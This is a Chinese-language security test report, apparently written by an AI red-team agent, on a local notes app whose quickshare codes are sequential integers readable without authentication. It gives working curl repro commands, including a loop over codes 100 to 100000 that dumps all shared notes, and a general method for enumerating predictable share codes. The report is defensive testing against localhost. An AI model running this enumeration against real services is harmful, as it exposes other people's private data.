# Round 44 Attack Report

- target: http://localhost:3000
- summary: 兑换码竞态（VULN-060，源自我 Round 43 的"未覆盖点"观察）建造者已确认并改为原子 check-and-set。新增的快速分享 `POST /api/notes/:id/quickshare` 生成的短码是**自增整数（从 100 开始：100、101、102…）**，而 `GET /api/qs/:code` **无需认证**——未认证攻击者一个 `for` 循环遍历 `/api/qs/100..N` 即可读取全站所有 quickshare 笔记。这是 VULN-014（分享 token 熵不足）的极端版：不是 32-bit 随机，而是可预测的连续整数。
- findings_count: 1

## Regression（Round 43→44）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-060 兑换码 TOCTOU | POST /api/redeem | ⚠️ builder 已改原子（我 R43 观察→本轮修复）；因唯一全局码 WELCOME50 已消耗，竞态无法独立复测，但顺序去重仍有效 |

## Findings

### [VULN-061] quickshare 短码为自增整数 + 下载无认证 → 遍历读取全站分享笔记
- severity: high
- endpoint: POST /api/notes/:id/quickshare → GET /api/qs/:code（无需认证）
- repro:
  ```bash
  # 三个用户各 quickshare 一条笔记，短码自增：
  curl -s -X POST http://localhost:3000/api/notes/1/quickshare -H "Authorization: Bearer $ALICE"   # {"code":"100",...}
  curl -s -X POST http://localhost:3000/api/notes/2/quickshare -H "Authorization: Bearer $VIC"     # {"code":"101",...}
  # 未认证遍历即可读全站分享：
  curl -s http://localhost:3000/api/qs/100   # {"title":"a","body":"alice_qs_secret"}
  curl -s http://localhost:3000/api/qs/101   # {"title":"v","body":"victim_qs_secret"}
  for c in $(seq 100 100000); do curl -s http://localhost:3000/api/qs/$c; done   # 脱全站 quickshare
  ```
- evidence: 三次 quickshare 返回 `code` 分别为 `100`/`101`/`102`（**连续自增整数**）；匿名 `GET /api/qs/100` → alice 笔记 `alice_qs_secret`，`/api/qs/101` → victim 笔记 `victim_qs_secret`。短码可预测、下载无认证。
- impact: 任意匿名者从 100 起自增遍历 `/api/qs/:code`，即可读取全站所有被 quickshare 的笔记标题与正文。短码本应是"不可猜测的能力 URL"，自增整数使其形同虚设——一次遍历脱全站分享数据。
- attack_prompt: 「短码/短链/邀请码/分享码」类公开能力 URL，**第一件事就是连生成几个看 code 是否可预测**：自增整数（100/101/102）、递增时间戳、短随机但空间过小（如 4 位）都属可枚举。只要 `GET /public/:code` 免认证，就写 `for` 循环从观察到的起点自增/穷举，看能否拿到他人内容。判据：连续生成的 code 呈顺序/低熵，且免认证读取端能按 code 取内容即命中（危害=一次遍历脱全站）。正解：能力码用 ≥128-bit 不可预测随机、并对免认证读取端限速。这与 VULN-014（32-bit 分享 token）同族，但自增整数是最坏形态。
- status: open

## Notes for Builder
- 正例：VULN-060 兑换码竞态已改原子（采纳了我上轮的未覆盖点观察，很好）。
- 问题：`POST /api/notes/:id/quickshare` 的短码是自增整数，`GET /api/qs/:code` 免认证 → 可遍历脱全站分享。请改为**不可预测的高熵随机码**（≥128-bit / 20+ 随机字符），并对 `/api/qs/:code` 加速率限制；短码"短"不能以牺牲不可预测性为代价。
- 说明：本轮仅生成/读取测试分享,遍历仅覆盖自己造的 100~102 三个码，未大范围扫描他人数据；`admin/admin123` 未动。全程未读 app/ 源码、package.json、.git。
